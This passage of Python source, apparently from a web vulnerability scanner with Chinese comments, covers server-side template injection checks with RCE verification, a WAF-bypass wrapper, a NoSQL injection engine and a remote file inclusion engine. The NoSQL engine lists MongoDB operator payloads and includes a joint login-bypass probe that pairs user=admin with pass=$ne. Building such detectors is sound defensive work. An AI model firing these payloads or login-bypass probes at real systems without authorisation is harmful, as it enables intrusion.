        只有结果同样命中才认定是真实模板计算，排除“页面本就含 49”的巧合。
        """
        verify_payload, verify_expected = self._verify_pair(payload)
        if not verify_payload:
            return False
        if compliant:
            await asyncio.sleep(0.3)
        attack_url = build_attack_url(url, param, verify_payload, parsed_query)
        try:
            resp = await async_get(
                attack_url, session=session, no_retry=True,
                timeout=_converge_timeout(settings.timeout, _budget_remaining(_deadline)),
            )
            _status, text, _ = await _parse_response(resp)
            return bool(verify_expected in text and len(text) < 10000)
        except Exception as e:  # noqa: BLE001
            self.log_debug(f"SSTI 二次复核异常: {e}")
            return False

    def _verify_pair(self, payload: str):
        """根据 payload 前缀返回同语法的复核算式与期望结果。"""
        for prefix, vp, ve in self.L1_VERIFY_PAIRS:
            if payload.startswith(prefix):
                return vp, ve
        return None, None

    def _is_in_template_context(self, text: str, payload: str) -> bool:
        context_patterns = [
            r'\{\{.*?' + re.escape(payload) + r'.*?\}\}',
            r'\{%.*?' + re.escape(payload) + r'.*?%\}',
            r'\$\{.*?' + re.escape(payload) + r'.*?\}',
            r'<%=.*?' + re.escape(payload) + r'.*?%>',
        ]
        for pattern in context_patterns:
            if re.search(pattern, text, re.DOTALL):
                return True
        return False

    def _is_in_html_attribute(self, text: str, expected: str) -> bool:
        attr_patterns = [
            r'(?:class|id|data-[a-zA-Z-]+|style|src|href)\s*=\s*["\'][^"\']*' + re.escape(expected) + r'[^"\']*["\']',
            r'<[a-zA-Z]+[^>]*' + re.escape(expected) + r'[^>]*>',
        ]
        for pattern in attr_patterns:
            if re.search(pattern, text, re.IGNORECASE):
                return True
        return False

    WAF_BYPASS_MIN_BUDGET_S = 5.0

    async def try_waf_bypass(
        self,
        url: str,
        param: str,
        original_payload: str,
        parsed_query: str,
        session,
        waf_type: str,
        normal_resp: Tuple[int, str, Dict],
    ) -> Optional[Dict]:
        """把基类的 WAF 绕过链收敛进本引擎的 deadline（见 WAF_BYPASS_MIN_BUDGET_S）。"""
        _left = _budget_remaining(getattr(self, "_ssti_deadline", None))
        if _left <= self.WAF_BYPASS_MIN_BUDGET_S:
            self.log_debug(
                f"SSTI WAF 绕过预算不足（剩 {_left:.1f}s），跳过（避免绕过链吃掉引擎预算）")
            return None
        _cap = float(settings.waf_bypass_max_seconds or 15) + 1.0
        try:
            return await asyncio.wait_for(
                super().try_waf_bypass(
                    url, param, original_payload, parsed_query, session,
                    waf_type, normal_resp),
                timeout=_converge_timeout(_cap, _left),
            )
        except asyncio.TimeoutError:
            # Timeout = this round bypass failed: write the failure memory of the base class, avoid repeated retries of the same long chain in subsequent payloads.
            _failed = getattr(self, "_waf_bypass_failed", None)
            if isinstance(_failed, dict):
                _failed[(url, param)] = time.time()
            self.log_debug("SSTI WAF 绕过超时（已收敛），放弃该参数本轮绕过")
            return None
        except Exception as e:  # noqa: BLE001
            self.log_debug(f"SSTI WAF 绕过异常: {e}")
            return None

    async def _check_l2(
        self,
        url: str,
        param: str,
        normal_resp: Tuple[int, str, Dict],
        parsed_query: str,
        session,
        compliant: bool,
        _deadline: Optional[float] = None,
    ) -> Optional[Dict]:
        normal_text = normal_resp[1] if isinstance(normal_resp, tuple) else await normal_resp.text()

        for payload, expected, engine in self.L2_PAYLOADS:
            if _budget_remaining(_deadline) <= 0:
                self.log_debug("SSTI L2 预算耗尽，提前收口")
                break
            if compliant:
                await asyncio.sleep(0.3)

            attack_url = build_attack_url(url, param, payload, parsed_query)

            try:
                resp = await async_get(
                    attack_url, session=session, no_retry=True,
                    timeout=_converge_timeout(settings.timeout, _budget_remaining(_deadline)),
                )
                status, text, _ = await _parse_response(resp)

                if expected in text and len(text) < 10000 and (
                    len(expected) >= 3 or text.strip().lower() == expected.lower()
                ):
                    if expected not in normal_text:
                        return {
                            'url': url,
                            'parameter': param,
                            'payload': payload,
                            'type': f'SSTI-L2配置泄露({engine})',
                            'engine_confidence': '高',
                            'confidence': 'high',
                            'evidence': f"响应中包含配置信息: {self._extract_config_evidence(text, expected)}",
                            'diff_ratio': 0.5,
                            'engine': engine
                        }
                    else:
                        logger.debug(f"⏭️ SSTI L2 疑似误报: {expected} 在原始响应中已存在")

            except Exception as e:  # noqa: BLE001
                self.log_debug(f"SSTI L2 检测异常: {e}")

        return None

    async def _check_l3(
        self,
        url: str,
        param: str,
        normal_resp: Tuple[int, str, Dict],
        parsed_query: str,
        session,
        compliant: bool,
        _deadline: Optional[float] = None,
    ) -> Optional[Dict]:
        for payload, expected, desc in self.L3_PAYLOADS:
            if _budget_remaining(_deadline) <= 0:
                self.log_debug("SSTI L3 预算耗尽，提前收口")
                break
            if compliant:
                await asyncio.sleep(0.5)

            attack_url = build_attack_url(url, param, payload, parsed_query)

            try:
                resp = await async_get(
                    attack_url, session=session, no_retry=True,
                    timeout=_converge_timeout(settings.timeout, _budget_remaining(_deadline)),
                )
                status, text, _ = await _parse_response(resp)

                # Command execution successful. Must exclude candidates with 'payload original echoed back' to avoid L3 false confirmation.
                if (expected in text and payload not in text
                        and find_signature_outside_payload(text, [expected], payload)):
                    return {
                        'url': url,
                        'parameter': param,
                        'payload': payload,
                        'type': f'SSTI-L3 RCE验证({desc})',
                        'engine_confidence': '高',
                        'confidence': 'high',
                        'evidence': f"命令执行成功，响应包含: {self._extract_cmd_evidence(text, expected)}",
                        'diff_ratio': 0.5,
                        'rce_confirmed': True
                    }

            except Exception as e:  # noqa: BLE001
                self.log_debug(f"SSTI L3 检测异常: {e}")

        return None

    def _detect_template_engine(self, text: str) -> List[str]:
        detected = []
        text_lower = text.lower()
        for engine, signatures in self.ENGINE_SIGNATURES.items():
            for sig in signatures:
                if sig in text_lower:
                    detected.append(engine)
                    break
        return detected

    def _extract_config_evidence(self, text: str, expected: str) -> str:
        lines = text.split('\n')
        for line in lines:
            if expected in line:
                return line[:200]
        for line in lines:
            if 'SECRET' in line or 'KEY' in line or 'PASSWORD' in line:
                return line[:200]
        return text[:200]

    def _extract_cmd_evidence(self, text: str, expected: str) -> str:
        lines = text.split('\n')
        for line in lines:
            if expected in line:
                return line[:200]
        cmd_indicators = ['uid=', 'root:', 'nobody:', 'www-data', 'daemon']
        for line in lines:
            for indicator in cmd_indicators:
                if indicator in line:
                    return line[:200]
        return text[:200]


# ============================================================
# NoSQLEngine
# ============================================================
class NoSQLEngine(BaseEngine):
    """NoSQL 注入检测引擎"""

    name = "nosql"
    description = "NoSQL 注入检测引擎"

    priority_params = [
        "id", "user", "uid", "email", "username", "login",
        "search", "query", "filter", "where", "sort", "order",
        "token", "api_key", "session", "cookie"
    ]

    payloads = [
        ('{"$ne": ""}', "MongoDB $ne(不等于)"),
        ('{"$gt": ""}', "MongoDB $gt(大于)"),
        ('{"$gte": ""}', "MongoDB $gte(大于等于)"),
        ('{"$lt": ""}', "MongoDB $lt(小于)"),
        ('{"$lte": ""}', "MongoDB $lte(小于等于)"),
        ('{"$regex": ".*"}', "MongoDB $regex(正则)"),
        ('{"$regex": "^.*$"}', "MongoDB $regex(全匹配)"),
        ('{"$in": ["admin"]}', "MongoDB $in(包含)"),
        ('{"$nin": [""]}', "MongoDB $nin(不包含)"),
        ('{"$where": "1==1"}', "MongoDB $where(JS表达式)"),
        ('{"$where": "this.role == \"admin\""}', "MongoDB $where(JS注入)"),
        ('{"$or": [{"$ne": ""}]}', "MongoDB $or(或)"),
        ('{"$and": [{"$ne": ""}]}', "MongoDB $and(与)"),
        ('{"$exists": true}', "MongoDB $exists(存在)"),
        ('{"$type": 2}', "MongoDB $type(类型)"),
        ('["$ne"]', "数组$ne"),
        ('["$gt"]', "数组$gt"),
        ('["$regex"]', "数组$regex"),
        ('["$where"]', "数组$where"),
        ('$ne=', "$ne=格式"),
        ('$gt=', "$gt=格式"),
        ('$regex=', "$regex=格式"),
        ('$where=', "$where=格式"),
        ('{"username": {"$ne": ""}}', "JSON $ne"),
        ('{"password": {"$ne": ""}}', "JSON $ne password"),
        ('{"username": {"$regex": ".*"}}', "JSON $regex"),
        ('{"$or": [{"username": ""}, {"username": {"$ne": ""}}]}', "JSON $or"),
        ('{"$ne": null}', "$ne null"),
        ('{"$ne": undefined}', "$ne undefined"),
        ('{"$ne": []}', "$ne 空数组"),
        ('{"$ne": {}}', "$ne 空对象"),
        ('{"$gt": null}', "$gt null"),
        ("' OR '1'='1", "SQL风格-OR"),
        ("' OR 1=1--", "SQL风格-OR注释"),
        ("' || '1'=='1", "SQL风格-OR字符串"),
        ('" OR "1"="1', "SQL风格-双引号"),
    ]

    #: Only keep phrases that **may only come from the database engine**.
    NOSQL_ERROR_INDICATORS = [
        'MongoError', 'MongoServerError', 'BSONTypeError',
        'unknown top level operator', 'unknown operator:',
        'not a valid operator', 'invalid operator:',
        'CastError', 'Cast to ObjectId failed',
        'duplicate key error',
        'Cannot apply $', 'cannot apply $',
        'bad query:',
        'MongoDB\\Driver\\Exception',
        'no such command:', 'not authorized on ',
        'CouchDB', 'no_usable_index',
    ]

    async def check(
        self,
        url: str,
        param: str,
        normal_resp: Tuple[int, str, Dict],
        parsed_query: str,
        session,
        **kwargs
    ) -> Optional[Dict]:
        # 2026-10-21: Unified budget approach (see header comments) - entry budget gate + timeout convergence per request
        _deadline = _resolve_deadline(kwargs)

        def _budget_left() -> float:
            """剩余预算（秒）。<=0 表示已无预算，调用方必须立即收口。"""
            return _budget_remaining(_deadline)

        if _budget_left() <= 0:
            self.log_debug(f"预算已耗尽（{param}），直接跳过 NoSQL 检测")
            return None

        if isinstance(normal_resp, tuple):
            _normal_status, _normal_text = normal_resp[0], normal_resp[1]
        else:
            _normal_status, _normal_text = normal_resp.status, await normal_resp.text()

        compliant = kwargs.get('compliant', False)
        is_static = kwargs.get('is_static', False)

        if _budget_left() >= _BUDGET_RESERVE_S:
            if not await self._is_nosql_target(url, session):
                self.log_debug(f"目标 {url} 不像 NoSQL 接口，跳过检测")
                return None

        payloads = self.reorder_payloads_by_param(param)
        if is_static:
            payloads = payloads[:8]

        _confirmed: Optional[Dict] = None

        _waf_tracker = WafBlockTracker(family_bail=_WAF_BLOCK_BAIL)
        _payload_families = [classify_payload_family(_p) for _p, _ in payloads]

        for _idx, (payload, desc) in enumerate(payloads):
            _fam = _payload_families[_idx]
            if _waf_tracker.exhausted(_fam):
                continue
            if _budget_left() <= 0:
                self.log_debug(f"主 payload 循环预算耗尽（{param}），提前收口并返回已确认结果")
                break
            if compliant:
                await asyncio.sleep(0.3)

            attack_url = build_attack_url(url, param, payload, parsed_query)

            try:
                attack_resp = await async_get(
                    attack_url, session=session,
                    timeout=_converge_timeout(settings.timeout, _budget_left()),
                    no_retry=True,
                )

                if isinstance(attack_resp, tuple):
                    attack_status, attack_text = attack_resp[0], attack_resp[1]
                else:
                    attack_status, attack_text = attack_resp.status, await attack_resp.text()

                # Accuracy fix: server error/throttling/connection failure unrelated to payload, skip.
                # Exception (2026-10-30 poc_meta_lab testing): 5xx and response contains NoSQL error features when,
                # Scope consistent with sqli main loop (this file ~853): contains error features → continue with below error injection judgment.
                # Only status 0/429 (connection-level failure, no response body to judge) still skip as unstable.
                if attack_status in (0, 429) or attack_status >= 500:
                    if attack_status >= 500 and self._has_nosql_error(attack_text):
                        pass  # Contains NoSQL error features → continue with below error injection judgment.
                    else:
                        self.log_debug(f"攻击响应不稳定 (状态码 {attack_status})，跳过 payload: {payload[:30]}")
                        continue

                if attack_status in (403, 406) and len(attack_text) < 100:
                    self.log_debug(f"检测到 WAF 阻断 (状态码 {attack_status})，尝试绕过...")
                    bypass_result = await self.try_waf_bypass(
                        url, param, payload, parsed_query, session,
                        "unknown", normal_resp
                    )
                    if bypass_result:
                        _confirmed = bypass_result
                        break
                    _action = _waf_tracker.note_block(_fam, _payload_families[_idx + 1:])
                    if _action == 'skip_family':
                        self.log_debug(f"WAF 阻断族 {_fam} 已达阈值，仅放弃该族后续 payload")
                    if _action == 'abandon_param' and not _waf_tracker.protected_pending(_payload_families[_idx + 1:]):
                        self.log_debug("WAF 按族持续阻断且绕过未成功，停止该参数后续检测")
                        break
                    continue

                # R16t(2026-12-16): 报错特征（强证据）存在时不跑正文侧 WAF 签名（弱证据）分支。
                _evidence_ready = self._has_nosql_error(attack_text)
                waf_type = None if _evidence_ready else await self.detect_waf(attack_text)
                if waf_type:
                    self.log_debug(f"检测到 WAF ({waf_type})，尝试绕过...")
                    bypass_result = await self.try_waf_bypass(
                        url, param, payload, parsed_query, session,
                        waf_type, normal_resp
                    )
                    if bypass_result:
                        _confirmed = bypass_result
                        break
                    _action = _waf_tracker.note_block(_fam, _payload_families[_idx + 1:])
                    if _action == 'skip_family':
                        self.log_debug(f"WAF 阻断族 {_fam} 已达阈值，仅放弃该族后续 payload")
                    if _action == 'abandon_param' and not _waf_tracker.protected_pending(_payload_families[_idx + 1:]):
                        self.log_debug("WAF 按族持续阻断且绕过未成功，停止该参数后续检测")
                        break
                    continue

                if self._has_nosql_error(attack_text):
                    evidence = self._extract_nosql_error(attack_text)
                    _confirmed = {
                        'url': url,
                        'parameter': param,
                        'payload': payload,
                        'type': f'NoSQL注入({desc})',
                        'engine_confidence': '高',
                        'confidence': 'high',
                        'evidence': evidence,
                        'diff_ratio': 0.5
                    }
                    break

                has_diff, diff_ratio = self.has_response_diff(
                    normal_resp,
                    (attack_status, self.strip_payload_reflection(attack_text, payload), {}),
                    threshold=0.15
                )
                #
                # Must have NoSQL exclusive evidence to judge 'suspicious':
                _struct = self._nosql_structural_change(normal_resp, attack_text)
                if has_diff and _struct:
                    _confirmed = {
                        'url': url,
                        'parameter': param,
                        'payload': payload,
                        'type': f'NoSQL注入-疑似({desc})',
                        'engine_confidence': '中',
                        'confidence': 'medium',
                        'evidence': (f"响应长度异常变化 {diff_ratio:.1%}；"
                                     f"且出现结构性差异: {_struct}"),
                        'diff_ratio': diff_ratio,
                        'structural_evidence': _struct,
                    }
                    break
                if has_diff:
                    self.log_debug(
                        f"参数 {param} 长度变化 {diff_ratio:.1%} 但无结构性差异 "
                        f"⇒ 不判 NoSQL（回显/编码差异不足以证明注入）")
                    continue

            except Exception as e:  # noqa: BLE001
                self.log_debug(f"NoSQL 检测异常 {param}: {e}")

        # 2026-12-02 pico-nosql 一公里：凭据对联合门探测（joint-pair probe）。
        # 真实登录类 NoSQL 门是**两参数联合**的（user=admin 原值 + pass=$ne），
        # 单参数循环（payload 只打 param 一个位）打不开这种门——联合位缺失即
        # param_not_covered。这里在主循环未确认时补一发有界联合探测（≤2 请求）：
        # 仅当 query 里同时存在 user/pass/login/username/email/password 两位，
        # 取「兄弟位=原始值，当前位=$ne」与「兄弟位=admin，当前位=$ne」两种组合；
        # 判据复用 _nosql_structural_change（诚实红线：无结构差异不判）。
        if _confirmed is None and _budget_left() > 0:
            try:
                import json as _json
                from urllib.parse import urlparse as _up, parse_qsl as _pq, urlencode as _ue
                _pairs = _pq(_up(url).query, keep_blank_values=True)
                _cred_words = ("user", "username", "login", "email", "pass", "password")
                _present = [k for k, _ in _pairs if str(k).lower() in _cred_words]
                if param in _present and len(_present) >= 2:
                    _others = [k for k in _present if k != param]
                    _ne = '{"$ne": ""}'
                    _joint_forms = []
                    for _sib in _others[:1]:
                        _orig_val = dict(_pairs).get(_sib, "")
                        _joint_forms.append({_sib: _orig_val, param: _ne})
                        _joint_forms.append({_sib: "admin", param: _ne})
                    for _form in _joint_forms[:2]:
                        if _budget_left() <= 0:
                            break
                        _q = dict(_pairs)
                        _q.update(_form)
                        _joint_url = _up(url)._replace(query=_ue(_q)).geturl()
                        _resp = await async_get(
                            _joint_url, session=session,
                            timeout=_converge_timeout(settings.timeout, _budget_left()),
                            no_retry=True,
                        )
                        _j_text = _resp[1] if isinstance(_resp, tuple) else await _resp.text()
                        _struct = self._nosql_structural_change(normal_resp, _j_text)
                        # 认证态翻转信号（凭据门专属）：基线带显式失败标记
                        # （no match / incorrect / invalid / 无 flag 前缀的普通失败页），
                        # 联合响应整体不同且**未回显 payload** ⇒ 认证状态被联合载荷翻转。
                        # 这是凭据门的合法结构信号，不影响主循环的通用结构判据。
                        _fail_markers = ("no match", "incorrect", "invalid", "wrong password", "login failed")
                        _normal_text = str(normal_resp[1] if isinstance(normal_resp, tuple) else getattr(normal_resp, "text", ""))
                        _echoed = str(_form.get(param) or "") in _j_text
                        _auth_flip = (
                            any(mk in _normal_text.lower() for mk in _fail_markers)
                            and _j_text.strip() != _normal_text.strip()
                            and not _echoed
                        )
                        if _struct or _auth_flip:
                            _confirmed = {
                                'url': url,
                                'parameter': param,
                                'payload': _json.dumps(_form, ensure_ascii=False),
                                'type': 'NoSQL注入-疑似(凭据对联合门 $ne)',
                                'engine_confidence': '中',
                                'confidence': 'medium',
                                'evidence': (f"联合门差分: {_json.dumps(_form, ensure_ascii=False)} → "
                                             f"响应结构性差异: {_struct}；联合 URL={_joint_url}"),
                                'joint_pair': True,
                            }
                            break
                        if compliant:
                            await asyncio.sleep(0.3)
            except Exception as _je:  # noqa: BLE001 - 联合探测失败不影响主流程
                self.log_debug(f"NoSQL 联合探测异常 {param}: {_je}")

        return _confirmed

    async def _is_nosql_target(self, url: str, session) -> bool:
        url_lower = url.lower()
        if 'graphql' in url_lower:
            return False

        try:
            resp = await async_get(url, session=session, timeout=5, no_retry=True)
            if isinstance(resp, tuple):
                headers = resp[2]
            else:
                headers = resp.headers

            content_type = headers.get('Content-Type', '')
            if 'json' in content_type.lower() or 'graphql' in content_type.lower():
                return True
        except Exception:  # noqa: BLE001
            logger.debug("suppressed exception (engine audit)")

        return True

    _NOSQL_STRUCT_SIGNS = (
        "MongoError", "MongoServerError", "BSONTypeError",
        "unknown top level operator", "unknown operator",
        "Cannot apply $", "BadValue", "CastError",
        "Cast to ObjectId failed", "Cast to string failed",
        "no such command", "not authorized on",
        # CouchDB
        "{\"error\":\"bad_request\"", "no_usable_index",
    )

    def _nosql_structural_change(self, normal_resp, attack_text: str) -> str:
        """判断 NoSQL 注入是否留下**结构性**证据（而非单纯长度变化）。

        返回命中的结构信号（截断），找不到返回空串。

        **为什么必须有这一层**（2026-10-28 靶场实测）：
        原判据 `if has_diff:`（threshold=0.15）在任意回显参数上都成立 ——
        把 `{"$ne": ""}` 注入 `/input_xss?q=` 后页面原样（HTML 实体编码）回显，
        长度必然变化 ⇒ 判 `NoSQL注入-疑似`。实测 9 条类型错判里 4 条是 NoSQL，
        覆盖了 XSS/SSRF/LFI 三种完全不相关的端点。

        结构信号的两类：
          ① 响应体出现数据库**引擎错误**（说明 payload 真被当成查询执行了）；
          ② JSON 响应的 **key 集合**发生变化（说明查询语义被改变）。
        """
        bexp = str(attack_text or "")
        for sign in self._NOSQL_STRUCT_SIGNS:
            if sign.lower() in bexp.lower():
                return "db_error:%s" % sign[:40]

        try:
            import json as _json

            def _keys(t):
                s = str(t or "").strip()
                if not s or s[0] not in "{[":
                    return None
                try:
                    obj = _json.loads(s)
                except Exception:  # noqa: BLE001 - Fault tolerance for injection detection: Skip this payload on single request exception, proceed to next group
                    return None

                def _walk(o, out, depth=0):
                    if depth > 3:
                        return
                    if isinstance(o, dict):
                        out.update(str(k) for k in o)
                        for v in o.values():
                            _walk(v, out, depth + 1)
                    elif isinstance(o, list):
                        for v in o[:5]:
                            _walk(v, out, depth + 1)

                out = set()
                _walk(obj, out)
                return out

            k0 = _keys(normal_resp if isinstance(normal_resp, str) else "")
            k1 = _keys(bexp)
            if k0 is not None and k1 is not None and k0 != k1:
                added = sorted(k1 - k0)[:5]
                removed = sorted(k0 - k1)[:5]
                if added or removed:
                    return "json_keys:+%s/-%s" % (",".join(added) or "-",
                                                  ",".join(removed) or "-")
        except Exception:  # noqa: BLE001 - Structure comparison failure does not upgrade judgment.
            pass
        return ""

    def _has_nosql_error(self, text: str) -> bool:
        text_lower = text.lower()
        for indicator in self.NOSQL_ERROR_INDICATORS:
            if indicator.lower() in text_lower:
                return True
        return False

    def _extract_nosql_error(self, text: str) -> str:
        """截取命中错误特征的那一行；**没命中返回空串**。

        ⚠️ 原实现末尾有 `return text[:200]` 兜底 ⇒ 即使 `_has_nosql_error`
        为真也只是因为别的原因，也会把响应前 200 字节当"错误证据"。
        同一"兜底返回让判据恒真"的模式已在本仓库出现 5 次。
        """
        lines = str(text or "").split('\n')
        for line in lines:
            for indicator in self.NOSQL_ERROR_INDICATORS:
                if indicator.lower() in line.lower():
                    return line[:200]
        return ""


# ============================================================
# ============================================================
class RFIEngine(BaseEngine):
    """远程文件包含（RFI）检测引擎

    检测策略（证据优先，低误报）：
    1. 注入指向不存在域名的远程 URL，若后端尝试解析/包含远程资源，
       响应中会出现 PHP/JSP 的网络错误签名（getaddrinfo failed 等）；
    2. 辅以 A/B 响应差异校验（has_response_diff）确认。
    """

    name = "rfi"
    description = "远程文件包含（RFI）检测引擎"

    priority_params = [
        "page", "file", "path", "url", "include", "require",
        "module", "template", "view", "doc", "load", "lang",
        "content", "tpl", "src", "dir", "document",
    ]

    payloads = [
        ("http://rfi-probe-nonexistent-7f3a.invalid/x.php", "远程URL探测(不存在域名)"),
        ("//rfi-probe-nonexistent-7f3a.invalid/x.php", "协议相对URL探测"),
        ("http://rfi-probe-nonexistent-7f3a.invalid/x.txt", "远程TXT探测"),
        ("http://example.com/nonexistent-rfi-probe.php", "真实域名不存在路径"),
        ("https://rfi-probe-nonexistent-7f3a.invalid/x.php", "HTTPS远程URL探测"),
    ]

    RFI_ERROR_SIGNATURES = [
        "php_network_getaddresses",
        "getaddrinfo failed",
        "failed to open stream: http request failed",
        "failed to open stream: no suitable wrapper",
        "failed opening 'http",
        "failed opening '//",
        "include(): failed opening",
        "require(): failed opening",
    ]

    async def check(
        self,
        url: str,
        param: str,
        normal_resp: Tuple[int, str, Dict],
        parsed_query: str,
        session,
        **kwargs
    ) -> Optional[Dict]:
        if normal_resp is None or not isinstance(normal_resp, tuple) or len(normal_resp) < 2:
            try:
                resp = await async_get(url, session=session, timeout=5, no_retry=True)
                if isinstance(resp, tuple) and len(resp) >= 2:
                    normal_resp = (resp[0], resp[1] if resp[1] else "", resp[2] if len(resp) > 2 else {})
                else:
                    return None
            except Exception:  # noqa: BLE001 - If baseline response is not accessible, no conclusion for this detection leg, return None to avoid false positives
                return None

        normal_status = normal_resp[0]

        payloads = self.get_payloads(param)
        for payload, desc in payloads:
            try:
                attack_url = build_attack_url(url, param, payload, parsed_query)
                resp = await async_get(attack_url, session=session, timeout=10, no_retry=True)
                if not isinstance(resp, tuple) or len(resp) < 2:
                    continue

                status = resp[0]
                text = resp[1] or ""
                error_hit = self._match_rfi_error(text)

                if error_hit:
                    has_diff, diff_ratio = self.has_response_diff(normal_resp, (status, text, {}))
                    if has_diff or status != normal_status:
                        return {
                            'url': url,
                            'parameter': param,
                            'payload': payload,
                            'type': 'RFI',
                            'engine_confidence': '高（远程包含错误签名）',
                            'confidence': 'high',
                            'evidence': error_hit[:200],
                            'diff_ratio': diff_ratio,
                            'attack_url': attack_url,
                            'description': f"{desc}: 后端尝试包含远程资源并出现网络错误",
                        }

                elif status in (500, 502, 503) and normal_status not in (500, 502, 503):
                    has_diff, diff_ratio = self.has_response_diff(normal_resp, (status, text, {}))
                    if has_diff and diff_ratio > 0.4:
                        return {
                            'url': url,
                            'parameter': param,
                            'payload': payload,
                            'type': 'RFI(疑似)',
                            'engine_confidence': '中（响应异常）',
                            'confidence': 'medium',
                            'evidence': f"注入远程URL后响应 {status}（正常 {normal_status}），差异 {diff_ratio:.1%}",
                            'diff_ratio': diff_ratio,
                            'attack_url': attack_url,
                        }
            except asyncio.CancelledError:
                raise
            except Exception as e:  # noqa: BLE001 - Fault tolerance for injection detection: Skip this payload on single request exception, proceed to next group
                self.log_debug(f"RFI 检测异常 {param}: {e}")

        return None

    def _match_rfi_error(self, text: str) -> str:
        if not text:
            return ""
        text_lower = text.lower()
        for sig in self.RFI_ERROR_SIGNATURES:
            if sig in text_lower:
                for line in text.split('\n'):
                    if sig in line.lower():
                        return line.strip()
                return sig
        return ""


